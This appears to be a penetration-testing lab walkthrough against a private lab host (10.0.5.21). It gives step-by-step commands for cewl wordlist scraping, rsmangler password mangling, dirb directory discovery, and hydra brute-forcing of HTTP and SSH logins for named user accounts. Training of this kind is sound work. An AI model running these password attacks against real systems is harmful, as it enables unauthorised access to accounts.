### Extract wordlist from web server biography

Example Commands:

* `cewl -d 1  -w samwisewordlist.txt http://10.0.5.21/bios/samwise`
* `cewl -d 1  -w frodowordlist.txt http://10.0.5.21/bios/frodo`
* `cewl -d 1  -w pippinwordlist.txt http://10.0.5.21/bios/pippin`
* `cewl -d 1  -w bilbowordlist.txt http://10.0.5.21/bios/bilbo`
* `-d` is the depth
* `-w` write the output to a file

### Use rsmangler to create potential password list

Example Commands:

* `rsmangler –file pippinlist.txt -x 12 -m 9 -l -s -e -i -p -u -a –output pippinmangled.txt`
* `rsmangler –file frodolist.txt -x 12 -m 9 -l -s -e -i -p -u -a –output frodomangled.txt`
* `rsmangler –file bilbolist.txt -x 12 -m 9 -l -s -e -i -p -u -a –output bilbomangled.txt`
* `rsmangler –file samwiselist.txt -x 12 -m 9 -l -s -e -i -p -u -a –output samwisemangled.txt`
* `-x` max word length
* `-m` minimum word length
* `-l` lower case
* `-s` swap case of word
* `-e` add ed to end of word
* `-i` add ing to end of word
* `-p` permutate all words
* `-u` uppercase word
* `-a` create acronym of word

### Find out hidden website directories

Example Command:

* `dirb http://10.0.5.21/ -r`
* **-r** flag means run non-recursively

### Use hydra + mangled list to crack passwords

Example Commands:

* `hydra -l bilbo -P bilbomangled.txt -s 80 -f 10.0.5.21 http-get /secret/`
* `hydra -l frodo -P frodomangled.txt -s 80 -f 10.0.5.21 http-get /secret/`
* `hydra -l samwise -P samwisemangled.txt -s 80 -f 10.0.5.21 http-get /secret/`
* `hydra -l pippin -P pippinmangled.txt -s 80 -f 10.0.5.21 http-get /secret/`
* Note: make sure to use `capital P` in `-P` flag
* Go to the hidden directory `http://10.0.5.21/secret/` and a login prompt will appear. Test the credentials.

### User Hydra for Bruteforce SSH

Example Commands:

* `sudo hydra -l frodo.baggins -P frodomangled.txt 10.0.5.21 -t 6 ssh`
* `sudo hydra -l bilbo.baggins -P bilbomangled.txt 10.0.5.21 -t 6 ssh`
* `sudo hydra -l pippin.took -P pippinmangled.txt 10.0.5.21 -t 6 ssh`
* `-t` flag determines number of threads being used. More = faster.
* Notice users have different account structure (firstname.lastname) for accounts capable of SSH


